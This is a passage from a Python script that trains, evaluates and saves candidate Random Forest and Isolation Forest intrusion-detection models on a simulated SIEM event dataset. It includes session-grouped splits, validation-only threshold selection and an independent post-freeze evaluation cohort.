            split_description="held_out_test (seed=42, 20% sessions)",
            evaluation_status="PREVIOUSLY_INSPECTED_IN_PHASE_4_RE_EVALUATED_AT_FROZEN_THRESHOLD",
        ),
        "seven_case_evaluations": cases,
    }
    if df_untouched is not None:
        result["untouched_post_freeze_summary"] = _compute_combined_cohort_summary(
            evaluator,
            df_untouched,
            split_description="untouched_post_freeze_cohort (seed=9999, full independent session stream)",
            evaluation_status="UNTOUCHED_FIRST_LOOK_POST_FREEZE",
        )
    return result


def train_and_save_v2_candidate(seed: int = DEFAULT_SEED, force_regenerate: bool = False) -> Dict[str, Any]:
    if force_regenerate or not os.path.exists(V2_FEATURES_CSV):
        df, dataset_meta = save_v2_dataset(seed=seed)
    else:
        df = pd.read_csv(V2_FEATURES_CSV)
        dataset_meta = {
            "feature_schema_version": FEATURE_SCHEMA_VERSION,
            "feature_columns": list(FEATURE_COLUMNS_V2),
            "num_events": int(len(df)),
            "num_sessions": int(df["session_id"].nunique()),
            "class_distribution": {k: int(v) for k, v in df["attack_type"].value_counts().to_dict().items()},
            "seed": seed,
            "is_simulated": True,
            "note": "Loaded existing simulated V2 SIEM event-stream dataset.",
        }

    missing_cols = [c for c in FEATURE_COLUMNS_V2 if c not in df.columns]
    assert not missing_cols, f"Missing V2 feature columns: {missing_cols}"

    X_check = np.asarray(df[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    assert X_check.shape[1] == len(FEATURE_COLUMNS_V2)
    assert np.all(np.isfinite(X_check)), "Dataset contains NaN or Inf values!"

    # Leakage-free 60 / 20 / 20 session-grouped split
    df_train, df_val, df_test = split_sessions_60_20_20(df, seed=seed)

    X_train = np.asarray(df_train[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    y_train = np.asarray(df_train["attack_type"].values, dtype=str)
    g_train = np.asarray(df_train["session_id"].values, dtype=str)

    X_val = np.asarray(df_val[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    y_val = np.asarray(df_val["attack_type"].values, dtype=str)

    X_test = np.asarray(df_test[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    y_test = np.asarray(df_test["attack_type"].values, dtype=str)

    print(
        f"[*] Split sizes -> Train: {len(df_train)} ({df_train['session_id'].nunique()} sessions), "
        f"Val: {len(df_val)} ({df_val['session_id'].nunique()} sessions), "
        f"Test: {len(df_test)} ({df_test['session_id'].nunique()} sessions)"
    )

    # 1. Tune & select Random Forest V2 (using Macro F1 + minority/cold-start awareness)
    print("[*] Running 5-fold StratifiedGroupKFold Random Forest CV on training split...")
    _, cv_leaderboard = tune_rf_on_train(X_train, y_train, g_train, seed=seed)

    val_is_cold = (df_val.groupby("session_id").cumcount() == 0).values
    val_candidates: List[Dict[str, Any]] = []
    best_rf_pipe: Pipeline = None  # type: ignore[assignment]
    best_selection_score = -1.0
    best_rf_cfg: Dict[str, Any] = cv_leaderboard[0]

    for cfg in cv_leaderboard[:4]:
        pipe = _build_rf_pipeline(cfg, seed=seed)
        pipe.fit(X_train, y_train)
        val_pred = pipe.predict(X_val)
        val_macro_f1 = float(f1_score(y_val, val_pred, average="macro", zero_division=0))
        val_lat_f1 = float(f1_score(y_val, val_pred, labels=["Lateral Movement"], average="macro", zero_division=0))
        val_cold_f1 = float(f1_score(y_val[val_is_cold], val_pred[val_is_cold], average="macro", zero_division=0))
        val_acc = float(accuracy_score(y_val, val_pred))
        composite_sel = 0.5 * val_macro_f1 + 0.3 * val_lat_f1 + 0.2 * val_cold_f1
        val_candidates.append({
            "name": cfg["name"],
            "cv_macro_f1": cfg["cv_macro_f1_mean"],
            "val_macro_f1": round(val_macro_f1, 5),
            "val_lateral_movement_f1": round(val_lat_f1, 5),
            "val_cold_start_macro_f1": round(val_cold_f1, 5),
            "val_composite_selection_score": round(composite_sel, 5),
            "val_accuracy": round(val_acc, 5),
        })
        if composite_sel > best_selection_score:
            best_selection_score = composite_sel
            best_rf_pipe = pipe
            best_rf_cfg = cfg

    val_rf_eval = compute_detailed_evaluation(y_val, best_rf_pipe.predict(X_val), CLASSES)
    test_rf_eval = compute_detailed_evaluation(y_test, best_rf_pipe.predict(X_test), CLASSES)

    # Feature importance
    rf_model: RandomForestClassifier = best_rf_pipe.named_steps["classifier"]
    mdi_importances = {
        col: round(float(imp), 6)
        for col, imp in zip(FEATURE_COLUMNS_V2, rf_model.feature_importances_)
    }
    perm = permutation_importance(
        best_rf_pipe, X_val, y_val, n_repeats=5, scoring="f1_macro", random_state=seed, n_jobs=-1
    )
    perm_importances = {
        col: {"mean_f1_drop": round(float(m), 6), "std": round(float(s), 6)}
        for col, m, s in zip(FEATURE_COLUMNS_V2, perm.importances_mean, perm.importances_std)
    }
    ranked_mdi = sorted(mdi_importances.items(), key=lambda kv: kv[1], reverse=True)
    ranked_perm = sorted(perm_importances.items(), key=lambda kv: kv[1]["mean_f1_drop"], reverse=True)

    feature_importance_report = {
        "model_version": "v2.0.0",
        "mdi_importances": mdi_importances,
        "mdi_ranked": [{"feature": k, "importance": v} for k, v in ranked_mdi],
        "top_10_mdi": [{"feature": k, "importance": v} for k, v in ranked_mdi[:10]],
        "least_important_mdi": [{"feature": k, "importance": v} for k, v in ranked_mdi[-6:]],
        "max_mdi_share": ranked_mdi[0][1],
        "dominant_single_feature": bool(ranked_mdi[0][1] > 0.40),
        "validation_permutation_importance": [{"feature": k, **v} for k, v in ranked_perm],
    }

    # 2. Train & calibrate independent Isolation Forest V2 strictly on Training + Validation
    print("[*] Selecting V2 Isolation Forest contamination & threshold strictly on Validation (no test access)...")
    normal_train_mask = y_train == "Normal"
    X_train_normal = X_train[normal_train_mask]
    n_attack_excluded = int(np.sum(~normal_train_mask))

    best_iso_pipe, selected_contamination, selected_threshold, iso_pre_freeze_parts, threshold_report = (
        select_isolation_forest_on_validation(
            X_train_normal=X_train_normal,
            n_attack_excluded=n_attack_excluded,
            X_val=X_val,
            y_val=y_val,
            val_is_cold=val_is_cold,
            seed=seed,
            max_normal_fpr=MAX_VALIDATION_NORMAL_FPR,
        )
    )

    # Freeze configuration BEFORE any test or post-freeze evaluation
    test_is_cold = (df_test.groupby("session_id").cumcount() == 0).values
    frozen_test_iso_metrics = evaluate_frozen_isolation_forest(
        iso_pipe=best_iso_pipe,
        frozen_threshold=selected_threshold,
        X_eval=X_test,
        y_eval=y_test,
        eval_is_cold=test_is_cold,
        split_description="held_out_test (seed=42, 20% sessions)",
        evaluation_status="PREVIOUSLY_INSPECTED_IN_PHASE_4_RE_EVALUATED_AT_FROZEN_THRESHOLD",
    )

    # Generate independent untouched post-freeze evaluation cohort in memory (seed=9999)
    print("[*] Generating untouched post-freeze evaluation cohort in memory (seed=9999)...")
    untouched_raw = generate_raw_event_sessions(seed=9999)
    df_untouched, untouched_meta = build_v2_feature_dataset(untouched_raw)
    X_untouched = np.asarray(df_untouched[FEATURE_COLUMNS_V2].values, dtype=np.float64)
    y_untouched = np.asarray(df_untouched["attack_type"].values, dtype=str)
    untouched_is_cold = (df_untouched.groupby("session_id").cumcount() == 0).values

    untouched_rf_eval = compute_detailed_evaluation(y_untouched, best_rf_pipe.predict(X_untouched), CLASSES)
    untouched_iso_eval = evaluate_frozen_isolation_forest(
        iso_pipe=best_iso_pipe,
        frozen_threshold=selected_threshold,
        X_eval=X_untouched,
        y_eval=y_untouched,
        eval_is_cold=untouched_is_cold,
        split_description="untouched_post_freeze_cohort (seed=9999, full independent session stream)",
        evaluation_status="UNTOUCHED_FIRST_LOOK_POST_FREEZE",
    )

    evaluated_at = datetime.now(timezone.utc).isoformat()
    iso_eval_report = {
        "model_version": "v2.0.0",
        "phase": "Phase 4.1 (Validation-Only Threshold Selection Correction)",
        "evaluated_at_utc": evaluated_at,
        "methodology": {
            "fit_split": "Normal training samples only (y_train == 'Normal')",
            "contamination_and_threshold_selection_split": "validation_only",
            "held_out_test_previously_inspected_in_phase_4": True,
            "held_out_test_re_evaluation_note": (
                "Because Phase 4 previously computed a test-set threshold sweep on the seed=42 held-out test split, "
                "seed=42 held-out test metrics are documented as previously inspected and frozen-re-evaluated. "
                "A fresh seed=9999 cohort generated strictly post-freeze serves as the untouched first-look evaluation."
            ),
            "untouched_post_freeze_seed": 9999,
            "untouched_post_freeze_cohort_meta": {
                "num_events": int(untouched_meta["num_events"]),
                "num_sessions": int(untouched_meta["num_sessions"]),
                "class_distribution": untouched_meta["class_distribution"],
            },
        },
        "training_data_isolation": {
            "normal_training_samples_used": int(len(X_train_normal)),
            "attack_training_samples_excluded": n_attack_excluded,
            "validation_or_test_used_in_fit": False,
        },
        "selected_configuration": {
            "algorithm": "IsolationForest",
            "pipeline_steps": ["SimpleImputer(strategy='median')", "StandardScaler", "IsolationForest"],
            "n_estimators": 200,
            "max_samples": "auto",
            "selected_contamination": selected_contamination,
            "selected_threshold": selected_threshold,
            "selection_split": "validation_only",
            "max_validation_normal_fpr_budget": MAX_VALIDATION_NORMAL_FPR,
            "raw_score_direction": (
                "sklearn decision_function: >0 inlier (normal), 0 boundary, <0 outlier (anomalous); "
                "converted via sigmoid(-5.0 * decision) to uncalibrated anomaly_score in (0, 1) where higher = more anomalous."
            ),
            "is_calibrated_probability": False,
        },
        "training_metrics": iso_pre_freeze_parts["training_metrics"],
        "validation_metrics": iso_pre_freeze_parts["validation_metrics"],
        "held_out_test_metrics": frozen_test_iso_metrics,
        "untouched_post_freeze_evaluation_metrics": untouched_iso_eval,
    }

    # 3. Cold-start vs sequential evaluation at the newly frozen threshold
    cold_start_report = evaluate_cold_start_and_probes(
        best_rf_pipe, df_test, best_iso_pipe, selected_threshold
    )
    cold_start_report["phase"] = "Phase 4.1 (Validation-Only Threshold Selection Correction)"
    cold_start_report["evaluated_at_utc"] = evaluated_at
    cold_start_report["frozen_threshold_used"] = selected_threshold
    cold_start_report["held_out_test_previously_inspected_in_phase_4"] = True
    cold_start_report["untouched_post_freeze_cohort_seed_9999"] = evaluate_cold_start_and_probes(
        best_rf_pipe, df_untouched, best_iso_pipe, selected_threshold
    )

    # 4. Save candidate artifacts under v2.0.0/ (never touch V1 or create active.json)
    os.makedirs(V2_ARTIFACT_DIR, exist_ok=True)
    trained_at = evaluated_at

    joblib.dump(best_rf_pipe, os.path.join(V2_ARTIFACT_DIR, "rf_pipeline.joblib"))
    joblib.dump(best_iso_pipe, os.path.join(V2_ARTIFACT_DIR, "iso_pipeline.joblib"))

    feature_schema_doc = {
        "schema_version": FEATURE_SCHEMA_VERSION,
        "num_features": len(FEATURE_COLUMNS_V2),
        "feature_columns": list(FEATURE_COLUMNS_V2),
        "default_time_window_minutes": DEFAULT_TIME_WINDOW_MINUTES,
        "default_high_risk_ports": sorted(DEFAULT_HIGH_RISK_PORTS),
        "classes": list(rf_model.classes_),
        "specifications": FEATURE_SPEC_V2,
    }

    split_summary = {
        "strategy": "StratifiedGroupKFold (60% train / 20% validation / 20% held-out test grouped by session_id)",
        "train": {
            "events": int(len(df_train)),
            "sessions": int(df_train["session_id"].nunique()),
            "class_distribution": {k: int(v) for k, v in df_train["attack_type"].value_counts().to_dict().items()},
        },
        "validation": {
            "events": int(len(df_val)),
            "sessions": int(df_val["session_id"].nunique()),
            "class_distribution": {k: int(v) for k, v in df_val["attack_type"].value_counts().to_dict().items()},
        },
        "test": {
            "events": int(len(df_test)),
            "sessions": int(df_test["session_id"].nunique()),
            "class_distribution": {k: int(v) for k, v in df_test["attack_type"].value_counts().to_dict().items()},
        },
        "session_overlap_verified_zero": True,
    }

    dataset_metadata_doc = {
        **dataset_meta,
        "dataset_csv": "backend/datasets/security_events_v2_features.csv",
        "dataset_csv_sha256": _sha256_file(V2_FEATURES_CSV),
        "splits": split_summary,
    }

    training_config_doc = {
        "model_version": "v2.0.0",
        "phase": "Phase 4.1 (Validation-Only Threshold Selection Correction)",
        "status": "CANDIDATE_UNACTIVATED",
        "previous_candidate_archives": [
            "backend/app/ml/models/v2.0.0/phase3_baseline/",
            "backend/app/ml/models/v2.0.0/phase4_archive/",
        ],
        "trained_at_utc": trained_at,
        "seed": seed,
        "random_forest": {
            "algorithm": "RandomForestClassifier",
            "pipeline_steps": ["SimpleImputer(strategy='median')", "RandomForestClassifier"],
            "standard_scaler_used": False,
            "selection_criterion": "0.5 * val_macro_f1 + 0.3 * val_lateral_f1 + 0.2 * val_cold_start_macro_f1",
            "selected_hyperparameters": {
                k: best_rf_cfg[k]
                for k in ("name", "n_estimators", "max_depth", "min_samples_split", "min_samples_leaf", "max_features", "class_weight")
            },
            "cv_leaderboard": cv_leaderboard,
            "validation_top4_selection": val_candidates,
        },
        "isolation_forest": iso_eval_report["selected_configuration"],
    }

    rf_evaluation_report_doc = {
        "model_version": "v2.0.0",
        "phase": "Phase 4.1 (Validation-Only Threshold Selection Correction)",
        "evaluated_at_utc": trained_at,
        "held_out_test_previously_inspected_in_phase_4": True,
        "validation_metrics": val_rf_eval,
        "held_out_test_metrics": test_rf_eval,
        "untouched_post_freeze_metrics_seed_9999": {
            "evaluation_status": "UNTOUCHED_FIRST_LOOK_POST_FREEZE",
            "seed": 9999,
            "num_events": int(len(df_untouched)),
            "num_sessions": int(df_untouched["session_id"].nunique()),
            **untouched_rf_eval,
        },
        "v1_comparison_note": (
            "V1 achieved 100.00% on an artificial 4,000-row disjoint pre-aggregated dataset with pre-split "
            "StandardScaler leakage; V2 is evaluated on a separate 17,850-event overlapping SIEM session-grouped "
            "test split including cold-start single-event sessions, plus a fresh seed=9999 post-freeze cohort."
        ),
    }

    with open(os.path.join(V2_ARTIFACT_DIR, "feature_schema.json"), "w", encoding="utf-8") as f:
        json.dump(feature_schema_doc, f, indent=2)
    with open(os.path.join(V2_ARTIFACT_DIR, "dataset_metadata.json"), "w", encoding="utf-8") as f:
        json.dump(dataset_metadata_doc, f, indent=2)
    with open(os.path.join(V2_ARTIFACT_DIR, "training_config.json"), "w", encoding="utf-8") as f:
        json.dump(training_config_doc, f, indent=2)
    with open(os.path.join(V2_ARTIFACT_DIR, "evaluation_report.json"), "w", encoding="utf-8") as f:
        json.dump(rf_evaluation_report_doc, f, indent=2)
    with open(os.path.join(V2_ARTIFACT_DIR, "feature_importance.json"), "w", encoding="utf-8") as f:
        json.dump(feature_importance_report, f, indent=2)
    with open(os.path.join(V2_ARTIFACT_DIR, "iso_evaluation_report.json"), "w", encoding="utf-8") as f:
        json.dump(iso_eval_report, f, indent=2)
    with open(os.path.join(V2_ARTIFACT_DIR, "threshold_evaluation_report.json"), "w", encoding="utf-8") as f:
        json.dump(threshold_report, f, indent=2)
    with open(os.path.join(V2_ARTIFACT_DIR, "cold_start_evaluation_report.json"), "w", encoding="utf-8") as f:
        json.dump(cold_start_report, f, indent=2)

    # 5. Evaluate combined detection behavior via standalone V2CandidateEvaluator
    raw_by_eid: Dict[str, Dict[str, Any]] = {}
    raw_jsonl_path = os.path.join(os.path.dirname(V2_FEATURES_CSV), "security_events_v2_raw.jsonl")
    if os.path.exists(raw_jsonl_path):
        with open(raw_jsonl_path, "r", encoding="utf-8") as f:
            for line in f:
                obj = json.loads(line)
                raw_by_eid[obj["event_id"]] = obj

    evaluator = V2CandidateEvaluator(artifacts_dir=V2_ARTIFACT_DIR)
    combined_report = evaluate_combined_detection_cases(
        evaluator, df_test, raw_by_eid, df_untouched=df_untouched
    )
    with open(os.path.join(V2_ARTIFACT_DIR, "combined_detection_report.json"), "w", encoding="utf-8") as f:
        json.dump(combined_report, f, indent=2)

    print(f"[+] RF Selected: {training_config_doc['random_forest']['selected_hyperparameters']}")
    print(f"[+] RF Held-Out Test -> Acc: {test_rf_eval['accuracy']:.4f} | Macro F1: {test_rf_eval['macro_f1']:.4f} | Lateral Recall: {test_rf_eval['per_class']['Lateral Movement']['recall']:.4f} | Normal FPR: {test_rf_eval['normal_false_positive_rate']:.4f}")
    print(f"[+] Cold-Start RF Test -> Macro F1: {cold_start_report['cold_start_test_subset']['rf_metrics']['macro_f1']:.4f}")
    print(f"[+] IsoForest Selected (Validation-Only) -> contamination={selected_contamination}, threshold={selected_threshold} | Test ROC-AUC: {iso_eval_report['held_out_test_metrics']['roc_auc']:.4f} | Untouched(9999) ROC-AUC: {iso_eval_report['untouched_post_freeze_evaluation_metrics']['roc_auc']:.4f}")
    print(f"[+] Saved all Phase 4.1 V2 candidate artifacts to {V2_ARTIFACT_DIR}")
    return {
        "training_config": training_config_doc,
        "rf_evaluation": rf_evaluation_report_doc,
        "iso_evaluation": iso_eval_report,
        "threshold_report": threshold_report,
        "cold_start_report": cold_start_report,
        "combined_report": combined_report,
    }


if __name__ == "__main__":
    train_and_save_v2_candidate(seed=DEFAULT_SEED)
